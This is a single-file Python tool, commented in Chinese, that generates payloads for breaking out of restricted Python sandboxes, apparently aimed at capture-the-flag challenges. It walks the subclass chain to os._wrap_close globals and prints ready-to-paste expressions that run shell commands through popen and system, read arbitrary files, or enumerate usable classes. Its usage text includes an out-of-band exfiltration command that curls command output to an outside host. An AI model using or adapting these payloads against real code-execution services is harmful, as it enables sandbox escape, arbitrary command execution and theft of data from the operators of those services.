#!/usr/bin/env python3
"""pyjail —— Python 受限环境逃逸载荷生成器(单文件,零依赖)。

定位:实战教训工具化。「在线 Python 执行 + 砍 builtins」是标准
题型,标准解法是 subclass 链走 `os._wrap_close.__init__.__globals__`,
但每轮临场手拼表达式慢且易错。本工具离线生成各类一器载荷,贴进执行框
即可。核心假设:目标环境能跑任意表达式/语句(只砍了 builtins,没禁
dunder)。若 dunder 也被过滤,先看 `--find` 的候选再谈。

链路(所有模式共用):
    g = [c for c in ().__class__.__base__.__subclasses__()
         if c.__name__ == "_wrap_close"][0].__init__.__globals__
    g 是 os 模块 globals(dict)——**取键用 g['popen'],getattr(g,...) 查
    的是 dict 属性不是键**(实测踩坑)。

用法:
  pyjail.py --popen 'cat /challenge/flag*'        # 回显命令输出(popen+read)
  pyjail.py --readfile /etc/hostname               # 读文件(open+read)
  pyjail.py --system 'curl http://x/?d=`id`'       # 无回显执行(配合 OOB)
  pyjail.py --find                                  # 枚举可用的 globals 宿主类
  pyjail.py --expr "print(g['listdir']('/'))"       # 自定义模板,{G} 占位
  可选:--class NAME(默认 _wrap_close)/ --index N(直接用下标,跳过名字匹配)
"""
from __future__ import annotations

import argparse
import sys

CHAIN_TMPL = (
    "g=[c for c in ().__class__.__base__.__subclasses__() "
    "if c.__name__=={name!r}][0].__init__.__globals__"
)


def build_chain(cls: str, index: int | None) -> str:
    if index is not None:
        return ("g=(().__class__.__base__.__subclasses__()"
                f"[{index}].__init__.__globals__)")
    return CHAIN_TMPL.format(name=cls)


FIND_PAYLOAD = """for i,c in enumerate(().__class__.__base__.__subclasses__()):
    try:
        gg=c.__init__.__globals__
        if 'system' in gg or 'popen' in gg:
            print(i, c.__name__)
    except Exception:
        pass"""


def main() -> int:
    ap = argparse.ArgumentParser(description="Python 受限环境逃逸载荷生成器")
    ap.add_argument("--popen", metavar="CMD", help="执行命令并回显(popen+read)")
    ap.add_argument("--readfile", metavar="PATH", help="读文件回显(open+read)")
    ap.add_argument("--system", metavar="CMD", help="无回显执行 system(配合 OOB/写文件)")
    ap.add_argument("--find", action="store_true",
                    help="枚举 __init__.__globals__ 里含 system/popen 的类(备 _wrap_close 缺席时)")
    ap.add_argument("--expr", metavar="PY",
                    help="自定义表达式模板,用 {G} 代表 globals dict,如 \"print({G}['listdir']('/'))\"")
    ap.add_argument("--class", dest="cls", default="_wrap_close",
                    help="宿主类名(默认 _wrap_close)")
    ap.add_argument("--index", type=int, help="直接用 subclasses 下标(省名字匹配)")
    args = ap.parse_args()

    picked = sum([args.popen is not None, args.readfile is not None,
                  args.system is not None, args.find, args.expr is not None])
    if picked != 1:
        ap.error("只选一个模式:--popen / --readfile / --system / --find / --expr")

    if args.find:
        print(FIND_PAYLOAD)
        return 0

    chain = build_chain(args.cls, args.index)
    if args.popen is not None:
        print(f"{chain};print(g['popen']({args.popen!r}).read())")
    elif args.readfile is not None:
        # os globals 里没有内建 open:os.open(path,0)+fdopen 组合
        print(f"{chain};print(g['fdopen'](g['open']({args.readfile!r},0)).read())")
    elif args.system is not None:
        print(f"{chain};g['system']({args.system!r})")
    else:  # expr
        print(f"{chain};" + args.expr.replace("{G}", "g"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
